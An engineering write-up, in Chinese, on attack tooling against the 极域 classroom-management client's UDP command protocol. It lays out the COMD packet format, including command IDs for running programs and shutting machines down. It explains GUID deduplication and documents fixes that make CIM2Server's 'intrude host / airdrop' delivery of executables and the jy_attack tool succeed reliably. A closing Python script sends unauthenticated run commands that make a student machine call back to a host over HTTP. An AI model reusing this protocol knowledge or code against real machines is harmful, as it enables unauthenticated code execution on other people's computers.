# 极域 COMD 的 GUID 去重机制 —— “局域网风水不好”的真正原因

> 记录时间：2026-12-20
> 起因：CIM2Server「入侵主机 / 空降」在 192.168.75.128 → 192.168.75.129 上“30 秒内没有来取文件”，
> 但手动 `curl http://192.168.75.128:8000/c` 正常、极域控制台发命令也正常。
> 顺带解释了长期被归因为“风水不好”的一批玄学现象。

---

## 0. 一句话结论

**极域学生端（StudentMain）按 COMD 包头里的 16 字节 GUID 对命令去重：同一个 GUID 的命令在整个
StudentMain 进程生命周期内只执行一次，之后再来同 GUID 的包会被静默丢弃——不执行、不报错、不回包。**

所以很多“时灵时不灵”跟网络质量、时段、学号、IP 都没关系，只跟一件事有关：

> **这条命令的 GUID，这台学生机的 StudentMain 之前见没见过。**

见过 → 丢；没见过 → 执行。就这么简单。

---

## 1. 为什么它看起来像“风水”

因为网络本身没有任何问题：UDP 4988 的包每次都准确送到了学生机（抓包可见），只是学生端收下后看了一眼
GUID，判定“这条我处理过了”，丢掉。

---

## 2. 机制细节（逆向 + 抓包实证）

### 2.1 COMD 包头

```
0x00 u32  magic       "DMOC" = 0x434F4D44
0x04 u32  version     0x00010000
0x08 u32  bodyLen     与真实流量保持一致用，不被校验
0x0C u8[16] GUID      ★ 去重键（本机制的主角）
0x1C u32  commandCode 协议层忽略（学生端自己注入 0x80000010）
0x20 u32  txn         仅用于回 ACK
0x24 u32  N           唯一被校验的长度 = payload 长度
0x28 u32  0           学生端不读
0x2C u32  category    ★ 分派用（0x200 应用命令 / 0x800 会话 / 0x4000 设备）
0x30 u32  flags       ★ 分派用
0x34 u32  cmdId       ★ 分派用（0x0F=运行程序，0x18=ShellExecute open，0x13/0x14 关机/重启 ...）
0x38 ...  参数（如 cmdId 0x0F：+0 回退标志、+8 路径 512B 槽、+520 参数 320B 槽、+840 show）
尾部 4 字节 NUL
```

长度校验（`LibBaseTrans!CCommandPacketHandler::ProcessPacket`）与字段取值（`StudentMain!sub_44BD50`）
的偏移依据见 `tools/test/README.md` 与 `修复说明.md`。GUID 在包头里的位置是 `0x0C..0x1B`。

### 2.2 去重行为（实机对照实验）

实验环境：宿主机 `192.168.75.1`，学生机 `.129`，直接对 `.129:4988` 发 COMD（cmdId 0x0F，跑一个
回连 HTTP 的 `curl` 作为“是否执行”的探针），HTTP 命中即证明命令被执行。

| 发送内容 | 结果 |
|---|---|
| 全新随机 GUID 的包 | **立即执行**（HTTP 命中） |
| 把上一步**已执行过**的 GUID 原样（或换命令、换参数）重发 | **静默丢弃**，无执行、无 HTTP 请求 |
| 再发一个新 GUID 的包 | 又立即执行 |
| 重启 `.129` 的 StudentMain（或重启学生机）后，再用那个旧 GUID | **又执行了** |

→ 去重状态绑定在 **GUID + StudentMain 进程生命周期**上：进程一换，缓存清零；进程内只要见过一次，
同 GUID 永远只算一次。

### 2.3 CS 里的直接推论

1. **重发必须换 GUID**：想靠“多补发几轮”提高 UDP 可靠性，每一轮都必须重新组包（GUID + txn 都换新），
   把同一个 `bytes` 反复 `sendto` 等于只发了一次，后面全被丢。
2. **每次启动程序都可能“自动复用”同一个 GUID**：任何用 `rand()`/`Random()`/固定常量/模板字节生成
   GUID、又没有正确播种的程序，重启后首包 GUID 自然完全一致 → 首轮有效、之后对同一批学生机全废。
3. **一次批量里多个目标共用同一 GUID 是可以的**（去重是按每台学生机自己的缓存算的，不同机器互不影响）；
   但同一台机器上重复执行同一动作必须换 GUID。
4. **“重启学生端就好了”= 清缓存**，它修的是 GUID 冲突，不是网络。

---

## 3. CIM2 为什么中招（已修）

`src/cim2/s06_deploy_http.cpp` 的 `BuildComd()` 原本：

```cpp
for (int i = 0; i < 16; ++i) pkt.push_back((char)(std::rand() & 0xFF));
PutU32(pkt, (uint32_t)std::rand());
```

全项目没有任何 `srand()` 调用。MinGW 的 `std::rand()` 未播种时固定从种子 1 起算，于是：

- 每次启动 `CIM2Server.exe`，**第一个** COMD 包的 GUID 恒为
  `2923be84e16cd6ae529049f1f1bbe9eb`，txn 恒为 `0xbb3`；
- 后续包按 `rand()` 序列逐个走，但只要重启过服务端，序列又从同一个起点开始；
- 首次投递成功 → 学生机缓存该 GUID → 之后只要不重启学生端 / 不重启学生机，用同一 GUID 再投全部被丢
  → 日志表现为“文件已下发（HTTP 命中 1~2 次）后卡死 / 30 秒内没有来取文件”；
- 而且 6s/15s 的“补发”周期原样复用同一个 `dlPkt`（同 GUID），补发等于白补。

### 修复（已落地并在 `.128 → .129` 验证）

- `s06_deploy_http.cpp` 新增 `FreshGuid16()`：
  - 优先 `advapi32!SystemFunction036`（`RtlGenRandom`，CSPRNG）；
  - 失败时用 `GetTickCount64 / QueryPerformanceCounter / PID / TID / 原子递增序号` 做 splitmix 混合，
    保证跨进程、跨重启都不重复。
- `BuildComd()` 每个包都调用 `FreshGuid16()` 生成 GUID；`txn` 改为独立原子递增序列。
- 同一次投递的 3 个冗余副本仍共用同一 GUID（同一条命令的冗余拷贝，没必要换）；补发轮次、启动客户端
  的命令都各自新 GUID。

验证：不重启 `.129` 学生端的前提下，连续两次“重启 CIM2Server → 点空降”，抓包 GUID 分别为
`5f009f25…b178b5` / `e05014c9…29a01` 与 `b5d88441…5cce2d7` / `c0017353…df4dfa`，均不同于旧固定值且互不
相同，两次投递都成功落盘（`c4b.exe`、`c32.exe`）。细节见 `修复说明.md` 末尾追加节。

---

## 4. `jy_attack`（D:\极域系列\极域逆向\01_工具与套件\极域控制台，极域控制台）有没有同样问题？

### 4.1 结论：**没有同一个 bug**

`core/protocol.py` 的 `comd()`：

```python
guid = os.urandom(16) if guid is None else guid
```

每次组包（每次 `P.p_run` / `P.p_open` / `app()` / `dev()` / `chat()`）默认都用 `os.urandom(16)`
现生成新 GUID，没有 `random` 未播种、没有固定常量、也没有“缓存一个包反复发”的路径。
逐项核对：

| 位置 | 行为 | 是否有 GUID 复用风险 |
|---|---|---|
| `core/protocol.py comd()` | 默认 `os.urandom(16)` | 无 |
| `ui.py _send()` | 每次点击先现组包再发 | 无（每次点击新 GUID） |
| `cli.py run()` / `send_one()` | 每条命令现组包 | 无 |
| `actions/delivery.py deliver()` | 每个目标 `P.p_run` 现组包；执行命令 `P.p_run(remote)` 现组包 | 原实现无重发 → 不存在复用；但也因此**UDP 丢一包就整次失败** |

（本轮之前抓包也侧面印证：jy_attack 发往 `.129` 的包 GUID 每条都不同，且能正常执行。）

### 4.2 但顺手补了相关的坑（本轮改动）

虽然不是同一个 bug，但和“风水”同源的两个薄弱点已一并加固：

1. **`actions/delivery.py` 原来只发一次、没有任何重发**。UDP 丢一个包 → 等满 `wait_download` 秒报超时，
   成功率完全靠天。现改为：
   - 每个目标独立判定是否已下载（HTTP 服务端记录 `client_address[0]` 到 `served_ips`）；
   - 没来取文件的目标，每 `RESEND_INTERVAL = 1.5s` **重新调用 `P.p_run` 组一份新包**补发
     （新 GUID + 新 txn，**绝不重发同一个 bytes**），轮次记在 `result["targets"][ip]["rounds"]`；
   - 只有真正下载过的目标 IP 才会收到后续“执行”命令（原实现是任意一个目标下载成功就给所有目标发执行）；
   - 日志会打 `尚未收到下载请求，补发第 N 轮下载指令（新 GUID）...`。
2. **`core/protocol.py` 的 `_txn_counter` 原来从 0 开始**（每次重启程序 txn 又是 1,2,3…）。txn 只用于
   ACK 关联，不是去重键，但为避免跨重启事务号撞车，改为 `os.urandom(4)` 随机起点后单调递增。

### 4.3 自检结果

- `python tests/test_delivery.py` → 17 项断言全部通过；
- `python tests/test_protocol.py` → 30 项断言全部通过（与第三方教师端逐字节同构不受影响）；
- `python tests/test_send.py` → 通过；
- 额外模拟：故意丢弃前两轮（模拟学生端已缓存那两个 GUID 不执行），第 3 轮新 GUID 被下载、随后收到
  执行命令。四轮 GUID 互不相同：
  `ff56a8dc…eb21` → `f76bb442…f6d0` → `b875f4f4…0c71`（下载）→ `59e5647c…4f01`（执行）。

> 注意：`dist/极域控制台.exe` 是 2026-11-18 打包的旧产物，本轮改动在源码里；要拿到新版行为需要按
> README §5 重新 `pyinstaller 极域控制台.spec`。

---

## 5. 给所有极域相关工具的通则（以后再写/再改工具照着做）

1. **每条要“真正执行”的命令都要有自己的新 GUID**，用 CSPRNG（`os.urandom(16)` /
   `RtlGenRandom` / `BCryptGenRandom`），不要用 `rand()`/`random` 不播种、不要用常量模板字节。
2. **重发 = 重新组包**。绝不允许 `pkt = build(...)` 后循环 `sendto(pkt)`；每轮重新 `build()`。
3. **排查口诀**：
   - 现象是“命令发了没反应，但同网段其它事都正常” → 先抓包看 16 字节 GUID 是否与之前某次相同；
   - “重启学生端/学生机就好、换台机器就好、过一会儿自己好” → 十有八九是 GUID 去重，不是网络；
   - 想验证：对同一台学生机连发两个只有 GUID 不同的同命令包——第二个若被忽略而第一个执行，即坐实。
4. 抓包/读包时看 GUID 位置：包起始偏移 `+0x0C`，16 字节，十六进制即 `DMOC` 头后第 12 字节起。

---

## 6. 附：最小验证脚本（在能发包的机器上跑）

```python
import os, socket, sys
sys.path.insert(0, r"D:\极域系列\极域逆向\01_工具与套件\极域控制台")
from core import protocol as P

TARGET = "192.168.75.129"      # 学生机
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)

# 1) 新 GUID 发一条无害命令（例如弹个提示或跑一个回连 curl 当探针）
pkt1 = P.p_run("curl.exe", '-s "http://192.168.75.1:18080/probe1"')
print("pkt1 guid:", P.decode(pkt1)["guid"])
s.sendto(pkt1, (TARGET, 4988))

# 2) 用同一个 GUID 换参数再发一次 —— 预期：学生端静默丢弃
pkt2 = P.p_run("curl.exe", '-s "http://192.168.75.1:18080/probe2"',
               guid=bytes.fromhex(P.decode(pkt1)["guid"]))
print("pkt2 guid:", P.decode(pkt2)["guid"])
s.sendto(pkt2, (TARGET, 4988))

# 3) 全新 GUID 再发一次 —— 预期：恢复执行
pkt3 = P.p_run("curl.exe", '-s "http://192.168.75.1:18080/probe3"')
print("pkt3 guid:", P.decode(pkt3)["guid"])
s.sendto(pkt3, (TARGET, 4988))

# 监听 18080 即可看到：probe1 命中、probe2 不命中、probe3 命中
```

---

**相关文件**
- 修复代码：`D:/极域系列/CIM2_IceFloe/src/cim2/s06_deploy_http.cpp`（`FreshGuid16()` / `BuildComd()`）
- 修复记录：`D:/极域系列/CIM2_IceFloe/修复说明.md` 末尾追加节
- 极域控制台源码：`D:/极域系列/极域逆向/01_工具与套件/极域控制台/core/protocol.py`、`actions/delivery.py`
